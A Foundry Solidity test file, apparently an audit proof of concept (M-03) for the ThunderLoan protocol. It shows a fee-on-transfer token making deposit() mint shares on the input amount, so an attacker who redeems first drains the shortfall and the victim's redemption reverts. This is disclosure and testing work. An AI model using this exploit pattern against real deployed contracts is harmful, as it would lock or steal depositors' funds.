// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Test } from "forge-std/Test.sol";
import { ThunderLoanUpgraded } from "../../src/upgradedProtocol/ThunderLoanUpgraded.sol";
import { AssetToken } from "../../src/protocol/AssetToken.sol";
import { CustomERC20Mock } from "../mocks/FeeTokenMocks.sol";
import { MockConstantProductPool } from "../mocks/MockConstantProductPool.sol";
import { MockPoolFactoryReal } from "../mocks/MockPoolFactoryReal.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";

/// @title PoC (M-03): fee-on-transfer underlying breaks deposit/redeem accounting (v2)
/// @notice deposit() mints shares from the input `amount`, but the vault only receives
///         amount * (1 - fee). A first mover redeems ~the full fee delta while the victim's
///         redemption permanently reverts on insufficient backing.
contract PocFeeOnTransferDeposit is Test {
    ThunderLoanUpgraded public tl;
    AssetToken public asset;
    CustomERC20Mock public tokenA;
    MockConstantProductPool public pool;
    MockPoolFactoryReal public factory;
    CustomERC20Mock public weth;

    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        ThunderLoanUpgraded tlImpl = new ThunderLoanUpgraded();
        weth = new CustomERC20Mock();
        tokenA = new CustomERC20Mock();
        // low-price pool so the oracle fee term stays negligible (isolate fee-on-transfer bug)
        pool = new MockConstantProductPool(tokenA, weth, 200_000e18, 200_000e18); // price = 1 weth/token
        tokenA.mint(address(pool), 200_000e18);
        weth.mint(address(pool), 200_000_000e18);
        factory = new MockPoolFactoryReal();
        factory.createPoolFor(address(tokenA), pool);
        ERC1967Proxy proxy = new ERC1967Proxy(address(tlImpl), "");
        tl = ThunderLoanUpgraded(address(proxy));
        tl.initialize(address(factory));
        vm.prank(address(this));
        asset = tl.setAllowedToken(tokenA, true);
    }

    function test_PoC_FeeOnTransfer_FirstMoverWins_VictimLocked() public {
        uint256 attackerAmt = 2e7 * 1e18;
        uint256 victimAmt = 1e7 * 1e18;
        tokenA.mint(attacker, attackerAmt);
        tokenA.mint(victim, victimAmt);

        // attacker deposits first: mints 2e7 shares, vault receives 1.98e7 (1% fee burned)
        vm.startPrank(attacker);
        tokenA.approve(address(tl), attackerAmt);
        tl.deposit(tokenA, attackerAmt);
        vm.stopPrank();
        uint256 attShares = asset.balanceOf(attacker);
        assertEq(attShares, attackerAmt, "minted on the INPUT amount, not the received amount");

        // victim deposits: mints 1e7 shares, vault receives only 9.9e6
        vm.startPrank(victim);
        tokenA.approve(address(tl), victimAmt);
        tl.deposit(tokenA, victimAmt);
        vm.stopPrank();

        uint256 vaultAfter = tokenA.balanceOf(address(asset));
        uint256 sharesTotal = asset.totalSupply();
        // backing/shares < 1 -> the pool can never honour all claims
        assertLt(vaultAfter, sharesTotal, "backing below claims straight after two honest deposits");

        // first mover redeems fully and succeeds
        vm.startPrank(attacker);
        tl.redeem(tokenA, attShares);
        vm.stopPrank();
        emit log_named_uint("vault backing after attacker redeem", tokenA.balanceOf(address(asset)));
        emit log_named_uint("victim claims (shares)", asset.balanceOf(victim));

        // victim's full redemption now reverts: backing left < claims (permanent lock)
        uint256 victimShares = asset.balanceOf(victim); // capture BEFORE prank (expectRevert target)
        vm.startPrank(victim);
        vm.expectRevert();
        tl.redeem(tokenA, victimShares);
        vm.stopPrank();
    }
}